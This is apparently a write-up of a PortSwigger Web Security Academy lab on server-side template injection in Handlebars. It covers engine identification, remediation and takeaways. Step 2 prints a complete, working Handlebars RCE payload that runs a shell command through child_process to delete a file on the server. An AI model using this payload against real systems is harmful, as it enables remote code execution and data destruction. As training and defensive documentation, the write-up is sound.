# Server-Side Template Injection in an Unknown Language (Handlebars)

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** Server-side template injection in an unknown language with a documented exploit
- **Difficulty:** Expert
- **Category:** Server-Side Template Injection
- **Vulnerability:** SSTI / RCE
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit

**CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **9.8 Critical**

**Evidence:** [request](../evidence/lab-18-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The product page renders the `message` parameter through a server-side template engine.

Submitting invalid template syntax returns an error that identifies the engine as Handlebars.

A documented Handlebars exploit is used to execute code and delete `/home/carlos/morale.txt`.

---

## 2. Steps to Reproduce

### Step 1: Identify the Template Engine

Request a product page with an invalid template expression in the `message` parameter.

The error message identifies Handlebars.

### Step 2: Use the Documented Exploit

Send the documented Handlebars RCE payload in the `message` parameter:

    {{#with "s" as |string|}}
      {{#with "e"}}
        {{#with split as |conslist|}}
          {{this.pop}}
          {{this.push (lookup string.sub "constructor")}}
          {{this.pop}}
          {{#with string.split as |codelist|}}
            {{this.pop}}
            {{this.push "return require('child_process').execSync('rm /home/carlos/morale.txt');"}}
            {{this.pop}}
            {{#each conslist}}
              {{#with (string.sub.apply 0 codelist)}}
                {{this}}
              {{/with}}
            {{/each}}
          {{/with}}
        {{/with}}
      {{/with}}
    {{/with}}

### Step 3: Verify the Result

The payload executes on the server and deletes `/home/carlos/morale.txt`.

The lab displays the solved confirmation.

---

## 3. Expected Behavior

User input should not be evaluated as a template expression.

---

## 4. Observed Behavior

The `message` parameter is passed to the Handlebars template engine and evaluated.

---

## 5. Security Impact

### Confirmed Impact

An attacker can execute arbitrary code on the server.

### Potential Impact

Full server compromise and data theft.

---

## 6. Root Cause

User-controlled input is concatenated into a server-side template and evaluated.

---

## 7. Remediation

1. Do not build templates from user input.
2. Pass user input as data, not as template code.
3. Use a sandboxed template engine where possible.
4. Restrict the template engine's access to dangerous objects.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- Error messages can reveal the template engine.
- Documented exploits exist for many engines.
- SSTI often leads to remote code execution.
- Templates must never be constructed from user input.

---

## 10. References

- [PortSwigger: Server-Side Template Injection](https://portswigger.net/web-security/server-side-template-injection)
- [PortSwigger: SSTI Exploiting](https://portswigger.net/web-security/server-side-template-injection/exploiting)
